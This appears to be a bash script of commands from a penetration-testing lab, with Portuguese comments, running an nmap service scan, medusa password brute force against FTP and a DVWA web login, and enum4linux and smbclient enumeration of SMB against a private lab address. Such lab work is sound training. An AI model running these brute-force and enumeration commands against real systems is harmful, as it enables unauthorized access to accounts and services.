#!/bin/bash
# Comandos utilizados no laboratório de força bruta e enumeração

# 1. Reconhecimento de portas e serviços
nmap -sT -sV -p 21,80,139,445 192.168.1.5

# 2. Força bruta em FTP
medusa -h 192.168.1.5 -U ../wordlists/users.txt -P ../wordlists/pass.txt -M ftp -t 4

# 3. Automação de login Web (DVWA)
medusa -h 192.168.1.5 -U ../wordlists/users.txt -P ../wordlists/pass.txt -M http \
  -m PAGE:'/dvwa/login.php' \
  -m FORM:'username=^USER^&password=^PASS^&Login=Login' \
  -m 'FAIL=Login failed' -t 2

# 4. Enumeração SMB / NetBIOS
enum4linux -a 192.168.1.5
smbclient -L //192.168.1.5 -U esdras
